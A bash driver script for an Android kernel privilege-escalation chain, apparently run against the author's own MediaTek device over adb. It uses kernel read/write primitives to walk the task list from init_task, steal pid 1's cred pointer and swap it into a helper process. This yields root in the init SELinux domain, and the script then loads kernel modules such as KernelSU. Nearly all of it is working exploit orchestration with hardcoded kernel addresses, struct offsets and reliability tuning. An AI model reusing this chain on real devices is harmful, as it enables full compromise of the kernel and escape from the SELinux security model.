#!/bin/bash
# drive_root22.sh — chain22 + the PID1-CRED UPGRADE (u:r:init:s0 daemon).
#
# Tonight's att5 proof: the keeper flip with STATIC init_cred (kernel sid 1)
# gives uid 0 + full caps BUT the SELinux domain u:r:kernel:s0 is a PRISON on
# this policy: loopmount denied, property-set replies denied, six file ops
# denied (G4-ROOT-ROUTE §5). The missing piece is the DOMAIN: pid 1's own
# cred object (u:r:init:s0) - init mounts, insmods and sets any property.
#
# chain22 only leaks + prints (zero device arithmetic: mksh is 32-bit and
# truncates kernel addresses). THIS driver (64-bit bash) fires the rest:
#   F2a read *(init_task.tasks.next) [static pair, no --raw flags]
#        payload = &pid1->tasks (the FIRST real entry of the global tasks
#        list is pid 1 BY CONSTRUCTION: init_task is the head and pid1 is
#        the first task ever forked - copy_process inserts at the tail, so
#        head.next = oldest = pid1. tasks@+0x508 triple-proven: leak at
#        +0x510 works every boot, copy_process inserts child+0x508 into
#        the +0x508 head, node/head share the offset.)
#        collateral: side write *(X+8)=L hits init_task+0x510 = tasks.prev
#        (the GLOBAL tasks tail) - REPAIRED by F2b with the leak's node.
#        (the init_task.children @ +0x10 idea is DEAD: on-device payload=0
#        two boots, dumps/chain22-att1/2 - either children is not at +0x10
#        or pid1's [task+0x820] parent names a non-swapper task.)
#   F2b write repair: --wptr <leak node> <init_task+0x510> --rawx
#        side write *(node+8)=init_task+0x510 -> keeper_task+0x510 (the
#        keeper's own tasks.prev) - the keeper never exits on a live
#        kernel (reboot kills it), the clobber is never walked.
#   F3 read pid1_task+0x7D8 --rawx  (comm verify: want 'init' in payload)
#        collateral: pid1 comm[8..15] garbage - cosmetic only.
#   F4 read pid1_task+0x640 --rawx  payload = PID1'S OWN CRED POINTER
#        collateral: pid1 thread_node.next <- boot_id slot (time bomb until
#        the round's deliberate reboot; SIGCHLD to init is group=0 so no
#        for_each_thread walk; nothing lists /proc/1/task on an idle device).
#   F5 write --wptr <pid1cred> <keeper+0x640> --raw  (getuid field)
#   F6 write --wptr <pid1cred> <keeper+0x800> --raw  (/proc status field)
#        side write: *(pid1cred+8) = target (pid1's gid becomes a kernel
#        pointer - Android init never checks its gid: benign, same class
#        as the morning-tolerated init_cred+8 writes).
# The keeper's getuid() flips on F5 -> daemon born WITH init's cred ->
# __system_property_set WORKS -> mission acceptance lives:
#   getprop debug.y7sf.daemon == i7rootd  AND  rootd run "id" -> uid=0.
# Then per-success: module bisect via the daemon + pstore grab + reboot.
set -u
cd "$(dirname "$0")/.." || exit 1
export MSYS_NO_PATHCONV=1
LOG=dumps/drive_root22.log
STATE=dumps/drive_root22.state
: > "$LOG"
SUCC=0
ATT=0
FAILSTREAK=0
SAMEBOOT=0
NS=y7sf
BOOTID_SLOT=0xffffff8009eaa630
TASKS_NEXT=0xffffff8009dfc248      # init_task+0x508 (&tasks.next) = pid1's node
TASKS_PREV=0xffffff8009dfc250     # init_task+0x510 (&tasks.prev) = the tail slot
say() { echo "[$(date +%H:%M:%S)] $*" | tee -a "$LOG"; }

adb_() { timeout "$1" scripts/devlock.sh scripts/y7adb.sh "${@:2}"; }

uptime_s() {
    adb_ 30 shell 'cut -d. -f1 /proc/uptime' 2>/dev/null | tr -dc '0-9'
}

BOOT_MIN=200   # v10: maturity experiment retired - att2 fired on a 430s
               # rounds fired at uptime 150-165s (boot storm: services still
               # spawning, scheduler churn); the morning's first success sat
               # on a 1580s boot. Battery hypothesis is DEAD (dumpsys: level
               # 100, USB charging, 33.5C). If the rate recovers here, this
               # number stays; if not, revert to 150 and diff v4/v5 paths.
wait_online() {
    local i u b
    rmdir /tmp/y7s-device.lock.d 2>/dev/null
    for i in $(seq 1 80); do
        u=$(uptime_s); u=${u:-0}
        if [ "$u" -gt "$BOOT_MIN" ] 2>/dev/null; then
            b=$(adb_ 30 shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
            if [ "$b" = "1" ]; then say "online uptime=${u}s boot_completed=1"; return 0; fi
        fi
        sleep 15
    done
    return 1
}

# fire a staging on-device and return the last payload= value on stdout.
# $1=X  $2=L  $3=flags  $4=tag  $5=lbl
# v9: THE regression fix. The morning's 4/4 recipe (G4-INIT-CRED-ROOT §2)
# ran every staging fire as `nohup ./g4y7s_w2x --keeper ... &` — detached
# --keeper processes that PARK after triggering and never exit. Tonight's
# stage() ran them FOREGROUND: fire, print, _exit() — and the w8-era
# lesson (7f16dc8) says "触发后进程不得退出（退出 notifier 链 0x38 panic）".
# That exit path is the ~20-25%-per-fire panic tax tonight. The v7 re-fire
# loop stays as the panic/miss discriminator: a panic'd kernel does not
# answer adb (uptime<40 = fresh reboot), a parked keeper just needs the
# .log polled longer.
stage() {
    local p try u
    for try in 1 2 3; do
        adb_ 40 shell "cd /data/local/tmp && setsid nohup ./g4y7s_w20 --keeper --wptr $1 $2 $3 --log c22_$4.$5.log > c22_$4.$5.out 2>&1 < /dev/null & sleep 1" >/dev/null 2>&1
        p=""
        for try2 in 1 2 3 4 5 6 7 8 9 10; do
            p=$(adb_ 30 shell "grep -o 'payload=0x[0-9a-f]*' /data/local/tmp/c22_$4.$5.log 2>/dev/null | tail -1" 2>/dev/null | tr -d '\r' | grep -o '0x[0-9a-f]*$')
            [ -n "$p" ] && break
            sleep 2
        done
        [ -n "$p" ] && { echo "$p"; return 0; }
        u=$(uptime_s); u=${u:-0}
        if [ "$u" -gt 0 ] && [ "$u" -lt 40 ] 2>/dev/null; then
            say "stage $5 try $try: device rebooted (panic mid-fire)"
            return 1
        fi
        if [ "$u" -ge 40 ] 2>/dev/null; then
            say "stage $5 try $try: miss but device alive (uptime=${u}s) - refiring"
            continue
        fi
        say "stage $5 try $try: adb unresponsive - retrying grep"
        sleep 3
    done
    return 1
}

run_chain() {  # $1=tag; 0=PHASE1-DONE (globals CH_*) 1=clean FAIL 2=panic 3=timeout
    local tag="$1" i out u sz dsz
    rmdir /tmp/y7s-device.lock.d 2>/dev/null
    adb_ 60 push scripts/chain22.sh /data/local/tmp/chain22.sh >/dev/null 2>&1
    adb_ 40 shell 'sed -i "s/\r$//" /data/local/tmp/chain22.sh' >/dev/null 2>&1
    sz=$(tr -d '\r' < scripts/chain22.sh 2>/dev/null | wc -c); sz=${sz:-0}
    dsz=$(adb_ 40 shell 'wc -c < /data/local/tmp/chain22.sh' 2>/dev/null | tr -dc '0-9')
    if [ -z "$dsz" ] || [ "$dsz" != "$sz" ]; then
        say "push verify failed (host=$sz dev=${dsz:-none})"
        return 1
    fi
    out=$(adb_ 40 shell "rm -f /data/local/tmp/c22_$tag.out; setsid sh /data/local/tmp/chain22.sh $tag > /data/local/tmp/c22_$tag.out 2>&1 < /dev/null & sleep 2; ls /data/local/tmp/c22_$tag.out; echo GO" 2>/dev/null)
    if ! echo "$out" | grep -q GO; then
        say "launch failed (no GO): $out"
        return 1
    fi
    sleep 65   # chain: sleep 55 + leak window; stay quiet (no new tasks)
    for i in $(seq 1 30); do
        out=$(adb_ 30 shell "cat /data/local/tmp/c22_$tag.out 2>/dev/null" 2>/dev/null)
        if echo "$out" | grep -q PHASE1-DONE; then
            CH_NODE=$(echo "$out" | grep -o 'node=0x[0-9a-f]*' | tail -1 | cut -d= -f2)
            CH_KPID=$(echo "$out" | grep -o 'kpid=[0-9]*' | tail -1 | cut -d= -f2)
            CH_RC640=$(echo "$out" | grep -o 'rc640=0x[0-9a-f]*' | tail -1 | cut -d= -f2)
            CH_RC800=$(echo "$out" | grep -o 'rc800=0x[0-9a-f]*' | tail -1 | cut -d= -f2)
            return 0
        fi
        if echo "$out" | grep -q FAIL; then
            say "chain verdict: $(echo "$out" | grep FAIL | tail -1)"
            return 1
        fi
        u=$(uptime_s); u=${u:-999}
        if [ "$u" -lt 40 ] 2>/dev/null; then say "panic (uptime=${u}s)"; return 2; fi
        sleep 10
    done
    return 3
}

snap() {  # $1=att, $2=tag — pull every c22_<tag>.* file
    local d="dumps/chain22-att$1" f
    mkdir -p "$d"
    for f in marks out keep.log f2a.out f2a.log f2b.out f3.out f3.log f4.out f4.log f5.out f5.log f6.out f6.log; do
        adb_ 40 shell "cat /data/local/tmp/c22_$2.$f" > "$d/c22_$2.$f" 2>/dev/null
        sed -i 's/\r$//' "$d/c22_$2.$f" 2>/dev/null
    done
}

upgrade() {  # $1=tag; 0=daemon up with init's cred (globals CH_*); 1=fail
    # v4: 4 fires/round total (leak + F2a + F4 + F5). The v3 6-fire recipe
    # died ~20-25% per fire: survival ~10%, never 3 in a row. Dropped:
    #  - F3 comm verify: tasks.next->pid1_task proved self-consistent three
    #    boots straight (page-aligned 0x..40000 every time);
    #  - F6 (+0x800 write): /proc status falls back to the shell cred that
    #    is still valid there; the CHANNEL verdict (daemon prop + rootd id)
    #    is the mission acceptance anyway.
    local tag="$1" TNX P1T PC1 st d
    # F2a: tasks.next (STATIC pair: no raw flags, tool adds the slide)
    TNX=$(stage "$TASKS_NEXT" "$BOOTID_SLOT" "" "$tag" f2a)
    case "$TNX" in
    0xffffff*) ;;
    *) say "F2a bad tasks.next: ${TNX:-none}"; return 1;;
    esac
    P1T=$(( TNX - 0x508 ))
    say "F2 tasks.next=$TNX pid1_task=$(printf '0x%x' "$P1T")"
    # F4: pid1's cred pointer (task+0x640)
    PC1=$(stage "$(( P1T + 0x640 ))" "$BOOTID_SLOT" --rawx "$tag" f4)
    case "$PC1" in
    0xffffff*) ;;
    *) say "F4 bad pid1 cred: ${PC1:-none}"; return 1;;
    esac
    say "F4 pid1_cred=$PC1"
    # F5: swap the keeper's cred field to pid1's cred (both runtime: --raw).
    # v6: the fire is idempotent and sometimes MISSES (att16: trigger landed,
    # keeper still Uid 2000, device alive) - re-fire up to 3 times while the
    # keeper is still alive; a miss costs ~12 s, a panic ends the round.
    local tries=0
    d=""
    st=""
    while [ "$tries" -lt 3 ]; do
        tries=$((tries+1))
        stage "$PC1" "$CH_RC640" --raw "$tag" f5 >/dev/null
        sleep 6   # keeper polls getuid at 200 ms; morph = prctl + prop set
        d=$(adb_ 30 shell "getprop debug.$NS.daemon" 2>/dev/null | tr -d '\r')
        [ "$d" = "i7rootd" ] && break
        st=$(adb_ 30 shell "grep -E '^(Name|Uid)' /proc/$CH_KPID/status 2>/dev/null" 2>/dev/null | tr -d '\r')
        case "$st" in
        *Uid:*2000*) say "F5 try $tries missed (keeper still shell)";;
        "") say "F5 try $tries: keeper gone (panic)"; break;;
        *) say "F5 try $tries: unexpected state '$st'"; break;;
        esac
    done
    say "upgrade verdict: daemon-prop=$d | $(echo "$st" | tr '\n' ' ')"
    [ "$d" = "i7rootd" ] && return 0
    return 1
}

full_acceptance() {  # mission: rootd run "id" -> uid=0
    local out
    out=$(Y7S_PREFIX=debug.$NS timeout 150 python tools/y7s_rootd.py run "id" 2>/dev/null | tr -d '\r')
    say "rootd id: $out"
    echo "$out" | grep -q 'uid=0'
}

root_run() {  # $1=cmd -> stdout of the run (channel-based, may fail)
    Y7S_PREFIX=debug.$NS timeout 150 python tools/y7s_rootd.py run "$1" 2>/dev/null | tr -d '\r'
}

bisect() {  # module-loading bisection via the daemon (init domain). $1=att
    local d="dumps/chain22-att$1" out P0 M0 P1 M1
    mkdir -p "$d"
    out=$(root_run "loopmount /data/media/0/hello0.img /dev/p0 ext2")
    say "bisect loopmount hello0: $out"
    P0=$(adb_ 30 shell 'grep -c " /dev/p0 " /proc/mounts' 2>/dev/null | tr -dc '0-9')
    out=$(root_run "insmod /dev/p0/hello0.ko")
    say "bisect insmod hello0: $out"
    M0=$(adb_ 30 shell 'grep -c hello /proc/modules' 2>/dev/null | tr -dc '0-9')
    say "BISECT0 mounted=${P0:-?} modules=${M0:-?}"
    out=$(root_run "loopmount /data/media/0/hello1s.img /dev/p1 ext2")
    say "bisect loopmount hello1s: $out"
    P1=$(adb_ 30 shell 'grep -c " /dev/p1 " /proc/mounts' 2>/dev/null | tr -dc '0-9')
    out=$(root_run "insmod /dev/p1/hello1.ko")
    say "bisect insmod hello1: $out"
    M1=$(adb_ 30 shell 'grep -c hello /proc/modules' 2>/dev/null | tr -dc '0-9')
    say "BISECT1 mounted=${P1:-?} modules=${M1:-?} (13=SELinux label, 8=LSM passed module fault, panic=ABI)"
    adb_ 30 shell 'cat /proc/modules' > "$d/modules.txt" 2>/dev/null
    adb_ 30 shell 'cat /proc/mounts | grep /dev/p' > "$d/mounts.txt" 2>/dev/null
    sed -i 's/\r$//' "$d/modules.txt" "$d/mounts.txt" 2>/dev/null
    echo "$(date +%H:%M:%S) BISECT0 p0=$P0 hello=$M0 BISECT1 p1=$P1 hello1=$M1" >> "$d/bisect.marks"
}

p2_attempt() {  # $1=att — P2 piggyback (564db75): KSU main-load try on a
    # banked success round, <=60s, panic here costs an already-counted boot.
    # Judgment: insmod ok + /proc/modules line = P2 wall passed;
    # errno 8/Unknown symbol = the 19-UND find_symbol wall (kmsg tail carries
    # the missing names for the build group); panic = ABI residue (pstore).
    local d="dumps/p2" out mnt ins kmsg
    mkdir -p "$d"
    out=$(root_run "loopmount /data/media/0/ksu-y7s.img /dev/pk ext2")
    say "P2 loopmount: $out"
    mnt=$(adb_ 30 shell 'grep -c " /dev/pk " /proc/mounts' 2>/dev/null | tr -dc '0-9')
    ins=$(root_run "insmod /dev/pk/kernelsu-y7s.ko")
    say "P2 insmod: $ins (mounted=${mnt:-?})"
    m=$(adb_ 30 shell 'grep -i kernelsu /proc/modules' 2>/dev/null | tr -d '\r')
    [ -n "$m" ] && say "P2 MODULES: $m"
    echo "$(date +%H:%M:%S) loopmount=$out mounted=${mnt:-?} insmod=$ins modules=$m" >> "$d/p2-att$1.marks"
    echo "$m" > "$d/p2-att$1-modules.txt" 2>/dev/null
    # kmsg tail for Unknown-symbol forensics: a deliberately failing
    # loopmount returns the last ~800 B of the kernel log in its reply.
    kmsg=$(root_run "loopmount /dev/null /dev/pz ext2")
    echo "$kmsg" >> "$d/p2-att$1.marks"
    sed -i 's/\r$//' "$d/p2-att$1.marks" 2>/dev/null
}

aee_check() {  # $1=att — list MTK AEE exception dumps via the root daemon.
    # The GhostLock panics leave nothing in pstore by root time (ring buffer
    # overwritten); MTK's AEE writes KE (kernel exception) bundles under
    # /data/aee_exp — the only surviving panic forensics. Needs root: the
    # daemon's `ls` reaches it even when the shell domain is denied.
    local out
    out=$(root_run "ls /data/aee_exp")
    say "AEE ($1): $out"
    [ -n "$out" ] && echo "$(date +%H:%M:%S) aee: $out" >> "dumps/chain22-att$1/aee.marks" 2>/dev/null
    return 0
}

grab_pstore() {  # $1=tag — channel first, blind copy fallback
    local f out
    f="dumps/pstore/pstore-$1-$(date +%Y%m%d-%H%M%S).txt"
    mkdir -p dumps/pstore
    out=$(Y7S_PREFIX=debug.$NS timeout 300 python tools/y7s_rootd.py tail /sys/fs/pstore/console-ramoops 16000 2>/dev/null)
    if [ -n "$out" ]; then
        printf '%s\n' "$out" > "$f"
        say "pstore: $f ($(wc -c < "$f") B)"
        return 0
    fi
    adb_ 40 shell "setprop debug.$NS.cmd 'copy /sys/fs/pstore/console-ramoops /data/local/tmp/pstore.txt #p1'" >/dev/null 2>&1
    sleep 4
    if adb_ 40 pull /data/local/tmp/pstore.txt "$f" >/dev/null 2>&1 && [ -s "$f" ]; then
        say "pstore(blind copy): $f ($(wc -c < "$f") B)"
        return 0
    fi
    say "pstore grab FAILED ($1)"
    return 1
}

while :; do
    ATT=$((ATT+1))
    echo "ATT=$ATT SUCC=$SUCC FAILSTREAK=$FAILSTREAK $(date +%H:%M:%S)" > "$STATE"
    say "=== attempt $ATT (validated successes: $SUCC, fail streak: $FAILSTREAK)"
    if ! wait_online; then
        say "device not coming back; one reboot poke"
        adb_ 60 reboot >/dev/null 2>&1
        if ! wait_online; then say "GAVE UP: offline"; echo "GAVE-UP offline" >> "$STATE"; exit 5; fi
    fi
    say "bootreason=$(adb_ 30 shell getprop ro.boot.bootreason 2>/dev/null | tr -d '\r')"
    rc=1; tries=0
    while [ "$rc" -eq 1 ] && [ "$tries" -lt 2 ]; do
        tries=$((tries+1))
        TAG="a${ATT}t${tries}"
        say "chain try $tries (tag $TAG)"
        run_chain "$TAG"; rc=$?
        snap "$ATT" "$TAG" 2>/dev/null
    done
    if [ "$rc" -ne 0 ]; then
        say "attempt $ATT failed pre-upgrade (rc=$rc)"
        FAILSTREAK=$((FAILSTREAK+1)); SUCC=0
        if [ "$FAILSTREAK" -ge 8 ]; then
            say "GAVE UP: 8 attempts without progress"; echo "GAVE-UP 8fails" >> "$STATE"; exit 4
        fi
        u=$(uptime_s); u=${u:-999}
        if [ "$u" -gt 150 ] 2>/dev/null; then
            say "deliberate reboot for a clean boot"
            adb_ 60 reboot >/dev/null 2>&1
        fi
        continue
    fi
    say "PHASE1 node=$CH_NODE kpid=$CH_KPID rc640=$CH_RC640 rc800=$CH_RC800"
    if ! upgrade "$TAG"; then
        FAILSTREAK=$((FAILSTREAK+1)); SUCC=0
        u=$(uptime_s); u=${u:-0}
        if [ "$u" -ge 200 ] 2>/dev/null && [ "$SAMEBOOT" -lt 2 ]; then
            # v11: the device is alive - do NOT pay the 3.5-min reboot cycle.
            # The discipline allows two tries per boot; the next round's
            # wait_online passes instantly (uptime already > BOOT_MIN) and a
            # new leak names the new chain's own keeper (the old one is an
            # older task, so the tail logic is unaffected).
            SAMEBOOT=$((SAMEBOOT+1))
            say "attempt $ATT: upgrade failed, device alive -> in-boot retry (sameboot=$SAMEBOOT)"
            continue
        fi
        say "attempt $ATT: upgrade failed -> reboot (2 in-boot tries used or device down)"
        SAMEBOOT=0
        adb_ 60 reboot >/dev/null 2>&1
        continue
    fi
    SAMEBOOT=0
    if ! full_acceptance; then
        say "attempt $ATT: daemon up but rootd channel failed -> not a full success"
        FAILSTREAK=$((FAILSTREAK+1)); SUCC=0
        adb_ 60 reboot >/dev/null 2>&1
        continue
    fi
    SUCC=$((SUCC+1)); FAILSTREAK=0
    say "attempt $ATT: FULL SUCCESS (streak $SUCC/3)"
    snap "$ATT" "$TAG" 2>/dev/null   # now the f2a..f6 logs exist: capture them
    if [ "$SUCC" -ge 3 ]; then
        say "DONE: 3 consecutive full successes"
        bisect "$ATT"          # final round: the mission's module bisection
        grab_pstore "succ$SUCC-att$ATT"
        echo "DONE SUCC=3 ATT=$ATT $(date +%H:%M:%S)" > "$STATE"
        exit 0
    fi
    # non-final successes: the bisect evidence is already banked (chain22-att1/
    # att3/att8); skip the ~2.5 min of bisect+pstore and go straight to the
    # next round - the 3-streak is the goal now.
    aee_check "$ATT"
    p2_attempt "$ATT"
    SAMEBOOT=0
    say "rebooting for the next round"
    adb_ 60 reboot >/dev/null 2>&1
done
